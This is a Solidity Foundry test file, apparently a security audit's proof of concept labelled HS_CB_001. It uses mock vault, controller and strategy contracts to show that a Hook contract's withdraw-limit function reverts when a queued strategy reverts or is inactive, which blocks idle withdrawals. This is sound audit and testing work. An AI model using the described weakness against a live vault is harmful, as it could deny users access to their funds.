// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.23;

import {Test} from "forge-std/Test.sol";
import {Hook} from "../../src/Hook.sol";

contract AllowAllAuthorizer {
    function isAuthorized(bytes32, address) external pure returns (bool) {
        return true;
    }

    function hasRole(bytes32, address) external pure returns (bool) {
        return true;
    }
}

contract FakeController {
    address public immutable VAULT;

    constructor(address vault) {
        VAULT = vault;
    }

    function reserveDepositInProgress() external pure returns (bool) {
        return false;
    }
}

contract FakeVault {
    struct StrategyParams {
        uint256 activation;
        uint256 last_report;
        uint256 current_debt;
        uint256 max_debt;
    }

    mapping(address => StrategyParams) public strategies;
    mapping(address => uint256) public balanceOf;
    uint256 public totalIdle;

    function isPaused() external pure returns (bool) {
        return false;
    }

    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }

    function setBalance(address owner, uint256 shares) external {
        balanceOf[owner] = shares;
    }

    function setTotalIdle(uint256 assets) external {
        totalIdle = assets;
    }

    function setStrategy(address strategy, uint256 activation, uint256 currentDebt) external {
        strategies[strategy] = StrategyParams({
            activation: activation,
            last_report: activation,
            current_debt: currentDebt,
            max_debt: currentDebt
        });
    }
}

contract RevertingStrategy {
    function maxRedeem(address) external pure returns (uint256) {
        revert("strategy maxRedeem unavailable");
    }

    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }

    function balanceOf(address) external pure returns (uint256) {
        return 0;
    }
}

contract HS_CB_001_POC is Test {
    function test_exploit_HS_CB_001_withdrawLimitRevertsBeforeIdleWithdrawCanProceed() external {
        address owner = address(0xBEEF);
        FakeVault vault = new FakeVault();
        RevertingStrategy strategy = new RevertingStrategy();
        FakeController controller = new FakeController(address(vault));
        Hook hook = new Hook(address(new AllowAllAuthorizer()), address(controller));

        hook.setWithdrawRateLimit(address(vault), type(uint128).max);

        vault.setBalance(owner, 100 ether);
        vault.setTotalIdle(50 ether);
        vault.setStrategy(address(strategy), block.timestamp, 100 ether);

        address[] memory queue = new address[](1);
        queue[0] = address(strategy);

        vm.expectRevert(bytes("strategy maxRedeem unavailable"));
        hook.available_withdraw_limit(owner, 0, queue);
    }

    function test_exploit_HS_CB_001_inactiveStrategyInQueueRevertsTheHook() external {
        address owner = address(0xBEEF);
        FakeVault vault = new FakeVault();
        address inactiveStrategy = address(0x5157);
        FakeController controller = new FakeController(address(vault));
        Hook hook = new Hook(address(new AllowAllAuthorizer()), address(controller));

        hook.setWithdrawRateLimit(address(vault), type(uint128).max);

        vault.setBalance(owner, 100 ether);
        vault.setTotalIdle(50 ether);

        address[] memory queue = new address[](1);
        queue[0] = inactiveStrategy;

        vm.expectRevert(bytes("inactive strategy"));
        hook.available_withdraw_limit(owner, 0, queue);
    }
}
